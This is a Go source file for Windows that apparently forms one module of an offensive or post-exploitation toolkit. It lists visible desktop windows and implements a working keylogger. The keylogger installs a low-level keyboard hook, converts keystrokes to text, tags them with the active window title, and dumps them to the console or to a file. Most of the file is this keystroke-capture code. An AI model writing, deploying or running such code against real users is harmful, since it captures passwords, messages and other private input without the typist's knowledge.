package main

import (
	"fmt"
	"os"
	"os/signal"
	"runtime"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

// user32 for desktop interaction
var (
	modUser32Desktop        = syscall.NewLazyDLL("user32.dll")
	procEnumWindows         = modUser32Desktop.NewProc("EnumWindows")
	procGetWindowTextW      = modUser32Desktop.NewProc("GetWindowTextW")
	procGetWindowThreadProcessId = modUser32Desktop.NewProc("GetWindowThreadProcessId")
	procIsWindowVisible     = modUser32Desktop.NewProc("IsWindowVisible")
	procGetForegroundWindow = modUser32Desktop.NewProc("GetForegroundWindow")

	// Keylogger
	procSetWindowsHookExW   = modUser32Desktop.NewProc("SetWindowsHookExW")
	procUnhookWindowsHookEx = modUser32Desktop.NewProc("UnhookWindowsHookEx")
	procCallNextHookEx      = modUser32Desktop.NewProc("CallNextHookEx")
	procGetMessageW         = modUser32Desktop.NewProc("GetMessageW")
	procPostThreadMessageW  = modUser32Desktop.NewProc("PostThreadMessageW")
	procGetKeyboardState    = modUser32Desktop.NewProc("GetKeyboardState")
	procToUnicodeEx         = modUser32Desktop.NewProc("ToUnicodeEx")
	procGetKeyState         = modUser32Desktop.NewProc("GetKeyState")
	procGetCurrentThreadId  = syscall.NewLazyDLL("kernel32.dll").NewProc("GetCurrentThreadId")
	procGetModuleHandleW    = syscall.NewLazyDLL("kernel32.dll").NewProc("GetModuleHandleW")
)

const (
	WH_KEYBOARD_LL = 13
	HC_ACTION      = 0
	WM_KEYDOWN     = 0x0100
	WM_SYSKEYDOWN  = 0x0104
	WM_QUIT        = 0x0012

	VK_BACK     = 0x08
	VK_TAB      = 0x09
	VK_RETURN   = 0x0D
	VK_SHIFT    = 0x10
	VK_CONTROL  = 0x11
	VK_MENU     = 0x12
	VK_PAUSE    = 0x13
	VK_CAPITAL  = 0x14
	VK_ESCAPE   = 0x1B
	VK_SPACE    = 0x20
	VK_PRIOR    = 0x21
	VK_NEXT     = 0x22
	VK_END      = 0x23
	VK_HOME     = 0x24
	VK_LEFT     = 0x25
	VK_UP       = 0x26
	VK_RIGHT    = 0x27
	VK_DOWN     = 0x28
	VK_SNAPSHOT = 0x2C
	VK_INSERT   = 0x2D
	VK_DELETE   = 0x2E
	VK_LWIN     = 0x5B
	VK_RWIN     = 0x5C
	VK_NUMPAD0  = 0x60
	VK_NUMPAD9  = 0x69
	VK_DECIMAL  = 0x6E
	VK_DIVIDE   = 0x6F
	VK_ADD      = 0x6B
	VK_SUBTRACT = 0x6D
	VK_MULTIPLY = 0x6A
	VK_LSHIFT   = 0xA0
	VK_RSHIFT   = 0xA1
	VK_LCONTROL = 0xA2
	VK_RCONTROL = 0xA3
	VK_LMENU    = 0xA4
	VK_RMENU    = 0xA5
	VK_NUMLOCK  = 0x90
	VK_SCROLL   = 0x91
	VK_OEM_1    = 0xBA // ;:
	VK_OEM_PLUS = 0xBB // =+
	VK_OEM_MINUS = 0xBD // -_
	VK_OEM_2    = 0xBF // /?
	VK_OEM_3    = 0xC0 // `~
	VK_OEM_4    = 0xDB // [{
	VK_OEM_5    = 0xDC // \|
	VK_OEM_6    = 0xDD // ]}
	VK_OEM_7    = 0xDE // '"
	VK_OEM_COMMA = 0xBC // ,<
	VK_OEM_PERIOD = 0xBE // .>
)

type KBDLLHOOKSTRUCT struct {
	VkCode      uint32
	ScanCode    uint32
	Flags       uint32
	Time        uint32
	DwExtraInfo uintptr
}

type MSG struct {
	Hwnd    uintptr
	Message uint32
	WParam  uintptr
	LParam  uintptr
	Time    uint32
	PtX     int32
	PtY     int32
}

type DesktopWindowInfo struct {
	PID         uint32
	ProcessName string
	Title       string
	Hwnd        uintptr
}

// Keylogger global state
var (
	klMutex      sync.Mutex
	klBuffer     []string
	klHook       uintptr
	klRunning    bool
	klThreadID   uint32
	klCallback   uintptr
	klLastTitle  string
	klLiveOutput bool
	klOutputFile string
)

// ---- Dispatcher ----

func runDesktop(args []string) {
	sub := ""
	if len(args) > 0 {
		sub = args[0]
	}

	switch sub {
	case "":
		fmt.Println("=== Desktop Information =================")
		printDesktopWindows()
		fmt.Println()
		printKeyloggerStatus()
	case "windows":
		printDesktopWindows()
	case "keylogger":
		if len(args) > 1 && args[1] == "stop" {
			stopKeylogger()
		} else {
			runKeylogger(args[1:])
		}
	default:
		fmt.Printf("Unknown desktop subcommand: %s\n", sub)
	}
}

// ========================================================================
// Window Enumeration
// ========================================================================

func printDesktopWindows() {
	fmt.Println("--- Desktop Windows (EnumWindows) ---")

	windows := enumDesktopWindows()
	if len(windows) == 0 {
		fmt.Println("  (no visible windows found)")
		return
	}

	fmt.Printf("%-30s %-8s %s\n", "Process", "PID", "Window Title")
	fmt.Println(strings.Repeat("-", 110))
	for _, w := range windows {
		procName := truncateString(w.ProcessName, 28)
		title := truncateString(w.Title, 70)
		fmt.Printf("%-30s %-8d %s\n", procName, w.PID, title)
	}
	fmt.Printf("\n  Total visible windows: %d\n", len(windows))
}

func enumDesktopWindows() []DesktopWindowInfo {
	var windows []DesktopWindowInfo
	var mu sync.Mutex

	cb := syscall.NewCallback(func(hwnd uintptr, lparam uintptr) uintptr {
		// Skip invisible windows
		ret, _, _ := procIsWindowVisible.Call(hwnd)
		if ret == 0 {
			return 1
		}
		// Skip empty titles
		title := getWindowTextDesktop(hwnd)
		if title == "" {
			return 1
		}

		var pid uint32
		procGetWindowThreadProcessId.Call(hwnd, uintptr(unsafe.Pointer(&pid)))

		procName := getProcessNameByPID(pid)

		mu.Lock()
		windows = append(windows, DesktopWindowInfo{
			PID:         pid,
			ProcessName: procName,
			Title:       title,
			Hwnd:        hwnd,
		})
		mu.Unlock()

		return 1
	})

	procEnumWindows.Call(cb, 0)

	sort.Slice(windows, func(i, j int) bool {
		if windows[i].ProcessName == windows[j].ProcessName {
			return windows[i].Title < windows[j].Title
		}
		return windows[i].ProcessName < windows[j].ProcessName
	})

	return windows
}

func getWindowTextDesktop(hwnd uintptr) string {
	buf := make([]uint16, 512)
	ret, _, _ := procGetWindowTextW.Call(hwnd, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
	if ret == 0 {
		return ""
	}
	return syscall.UTF16ToString(buf[:ret])
}

// ========================================================================
// Keylogger
// ========================================================================

func runKeylogger(args []string) {
	timeout := 15
	klLiveOutput = false
	klOutputFile = ""

	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--timeout", "-t":
			if i+1 < len(args) {
				fmt.Sscanf(args[i+1], "%d", &timeout)
				i++
			}
		case "--output", "-o":
			if i+1 < len(args) {
				klOutputFile = args[i+1]
				i++
			}
		case "--live", "-l":
			klLiveOutput = true
		case "start":
			continue
		}
	}

	if klOutputFile != "" {
		fmt.Printf("--- Keylogger ---\n")
		fmt.Printf("  Recording keystrokes for %d seconds...\n", timeout)
		fmt.Printf("  Output file: %s\n", klOutputFile)
		fmt.Printf("  Press Ctrl+C to stop early.\n\n")
	} else if klLiveOutput {
		fmt.Printf("--- Keylogger (Live) ---\n")
		fmt.Printf("  Recording keystrokes for %d seconds...\n", timeout)
		fmt.Printf("  Press Ctrl+C to stop early.\n\n")
	} else {
		fmt.Printf("--- Keylogger ---\n")
		fmt.Printf("  Recording keystrokes for %d seconds...\n", timeout)
		fmt.Printf("  Press Ctrl+C to stop early.\n\n")
	}

	if err := startKeylogger(); err != nil {
		fmt.Printf("  [err] Failed to start keylogger: %v\n", err)
		return
	}
	defer stopKeylogger()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)

	select {
	case <-sigCh:
		fmt.Println("\n  Interrupted, stopping...")
	case <-time.After(time.Duration(timeout) * time.Second):
		fmt.Println("\n  Timeout reached, stopping...")
	}

	signal.Stop(sigCh)
	stopKeylogger()
	dumpKeyloggerBuffer()
}

func startKeylogger() error {
	klMutex.Lock()
	if klRunning {
		klMutex.Unlock()
		return nil
	}
	klBuffer = nil
	klLastTitle = ""
	klRunning = true
	klCallback = syscall.NewCallback(hookProc)
	klMutex.Unlock()

	errCh := make(chan error, 1)

	go func() {
		runtime.LockOSThread()
		defer runtime.UnlockOSThread()

		// Get current thread ID
		tid, _, _ := procGetCurrentThreadId.Call()
		klMutex.Lock()
		klThreadID = uint32(tid)
		klMutex.Unlock()

		// Get module handle
		hMod, _, _ := procGetModuleHandleW.Call(uintptr(unsafe.Pointer(&[]uint16{0}[0])))

		// Install hook
		hook, _, _ := procSetWindowsHookExW.Call(
			WH_KEYBOARD_LL,
			klCallback,
			hMod,
			0,
		)
		if hook == 0 {
			klMutex.Lock()
			klRunning = false
			klMutex.Unlock()
			errCh <- fmt.Errorf("SetWindowsHookExW failed")
			return
		}
		klMutex.Lock()
		klHook = hook
		klMutex.Unlock()

		errCh <- nil

		// Message loop — blocks until WM_QUIT
		var msg MSG
		for {
			ret, _, _ := procGetMessageW.Call(
				uintptr(unsafe.Pointer(&msg)),
				0, 0, 0,
			)
			if ret == 0 || ret == 0xFFFFFFFF {
				break
			}
		}

		// Unhook
		klMutex.Lock()
		if klHook != 0 {
			procUnhookWindowsHookEx.Call(klHook)
			klHook = 0
		}
		klRunning = false
		klMutex.Unlock()
	}()

	// Wait for hook result
	err := <-errCh
	// Give hook a moment to settle
	time.Sleep(50 * time.Millisecond)
	return err
}

func stopKeylogger() {
	klMutex.Lock()
	tid := klThreadID
	klMutex.Unlock()

	if tid != 0 {
		procPostThreadMessageW.Call(uintptr(tid), WM_QUIT, 0, 0)
		// Wait for the thread to stop
		for range 100 {
			klMutex.Lock()
			running := klRunning
			klMutex.Unlock()
			if !running {
				break
			}
			time.Sleep(10 * time.Millisecond)
		}
	}
}

func printKeyloggerStatus() {
	klMutex.Lock()
	running := klRunning
	bufLen := len(klBuffer)
	klMutex.Unlock()

	if running {
		fmt.Printf("  Keylogger: RUNNING (%d events in buffer)\n", bufLen)
	} else {
		fmt.Printf("  Keylogger: STOPPED\n")
	}
}

func dumpKeyloggerBuffer() {
	klMutex.Lock()
	data := klBuffer
	klBuffer = nil
	klMutex.Unlock()

	if len(data) == 0 {
		fmt.Println("  (no keystrokes captured)")
		return
	}

	output := strings.Join(data, "")
	summary := fmt.Sprintf("\n=== Captured Keystrokes ===\n%s\n=== End (%d events) ===\n", output, len(data))

	if klOutputFile != "" {
		if err := os.WriteFile(klOutputFile, []byte(summary), 0600); err != nil {
			fmt.Printf("  [err] Failed to write output file: %v\n", err)
			fmt.Print(summary)
		} else {
			fmt.Printf("  Keylogger output saved to: %s (%d bytes, %d events)\n",
				klOutputFile, len(summary), len(data))
		}
	} else {
		fmt.Println(summary)
	}
}

// ---- Hook Callback ----

func hookProc(nCode int, wParam, lParam uintptr) uintptr {
	if nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
		kh := (*KBDLLHOOKSTRUCT)(unsafe.Pointer(lParam))

		hwnd, _, _ := procGetForegroundWindow.Call()
		title := getWindowTextDesktop(hwnd)

		klMutex.Lock()
		if title != "" && title != klLastTitle {
			klLastTitle = title
			header := fmt.Sprintf("\n[Window: %s]\n", title)
			klBuffer = append(klBuffer, header)
			if klLiveOutput {
				klMutex.Unlock()
				fmt.Print(header)
				klMutex.Lock()
			}
		}
		ch := vkCodeToChar(kh.VkCode, kh.ScanCode, kh.Flags)
		if ch != "" {
			klBuffer = append(klBuffer, ch)
			if klLiveOutput {
				klMutex.Unlock()
				fmt.Print(ch)
				klMutex.Lock()
			}
		}
		klMutex.Unlock()
	}

	ret, _, _ := procCallNextHookEx.Call(klHook, uintptr(nCode), wParam, lParam)
	return ret
}

// ---- VK Code to Character ----

func vkCodeToChar(vkCode, scanCode, _ uint32) string {
	// Suppress modifier keys
	switch vkCode {
	case VK_SHIFT, VK_LSHIFT, VK_RSHIFT:
		return ""
	case VK_CONTROL, VK_LCONTROL, VK_RCONTROL:
		return ""
	case VK_MENU, VK_LMENU, VK_RMENU:
		return ""
	case VK_LWIN, VK_RWIN:
		return ""
	case VK_CAPITAL:
		return ""
	case VK_NUMLOCK:
		return ""
	case VK_SCROLL:
		return ""
	}

	// Named special keys
	switch vkCode {
	case VK_RETURN:
		return "\n"
	case VK_BACK:
		return "[BKSP]"
	case VK_TAB:
		return "[TAB]"
	case VK_ESCAPE:
		return "[ESC]"
	case VK_DELETE:
		return "[DEL]"
	case VK_UP:
		return "[UP]"
	case VK_DOWN:
		return "[DOWN]"
	case VK_LEFT:
		return "[LEFT]"
	case VK_RIGHT:
		return "[RIGHT]"
	case VK_HOME:
		return "[HOME]"
	case VK_END:
		return "[END]"
	case VK_PRIOR:
		return "[PGUP]"
	case VK_NEXT:
		return "[PGDN]"
	case VK_INSERT:
		return "[INS]"
	case VK_SNAPSHOT:
		return "[PRTSC]"
	case VK_PAUSE:
		return "[PAUSE]"
	}

	// Try ToUnicodeEx for character conversion
	var keyboardState [256]byte
	procGetKeyboardState.Call(uintptr(unsafe.Pointer(&keyboardState)))

	var chars [8]uint16
	uFlags := uint32(0)

	ret, _, _ := procToUnicodeEx.Call(
		uintptr(vkCode),
		uintptr(scanCode),
		uintptr(unsafe.Pointer(&keyboardState[0])),
		uintptr(unsafe.Pointer(&chars[0])),
		uintptr(len(chars)),
		uintptr(uFlags),
		0,
	)

	if ret > 0 {
		return syscall.UTF16ToString(chars[:ret])
	}

	// Fallback: standard ASCII ranges
	if vkCode == VK_SPACE {
		return " "
	}
	if vkCode >= 0x30 && vkCode <= 0x39 {
		return string(rune(vkCode))
	}
	if vkCode >= 0x41 && vkCode <= 0x5A {
		shift := int(getKeyState(VK_SHIFT))
		caps := int(getKeyState(VK_CAPITAL))
		if (shift&0x80 != 0) != (caps&0x01 != 0) {
			return string(rune('A' + vkCode - 0x41))
		}
		return string(rune('a' + vkCode - 0x41))
	}
	if vkCode >= VK_NUMPAD0 && vkCode <= VK_NUMPAD9 {
		return string(rune('0' + vkCode - VK_NUMPAD0))
	}

	// OEM keys
	switch vkCode {
	case VK_OEM_1:
		return ";"
	case VK_OEM_PLUS:
		return "="
	case VK_OEM_MINUS:
		return "-"
	case VK_OEM_2:
		return "/"
	case VK_OEM_3:
		return "`"
	case VK_OEM_4:
		return "["
	case VK_OEM_5:
		return "\\"
	case VK_OEM_6:
		return "]"
	case VK_OEM_7:
		return "'"
	case VK_OEM_COMMA:
		return ","
	case VK_OEM_PERIOD:
		return "."
	case VK_DECIMAL:
		return "."
	case VK_ADD:
		return "+"
	case VK_SUBTRACT:
		return "-"
	case VK_MULTIPLY:
		return "*"
	case VK_DIVIDE:
		return "/"
	}

	return fmt.Sprintf("[VK_0x%02X]", vkCode)
}

func getKeyState(vkCode int) uint32 {
	ret, _, _ := procGetKeyState.Call(uintptr(vkCode))
	return uint32(ret)
}
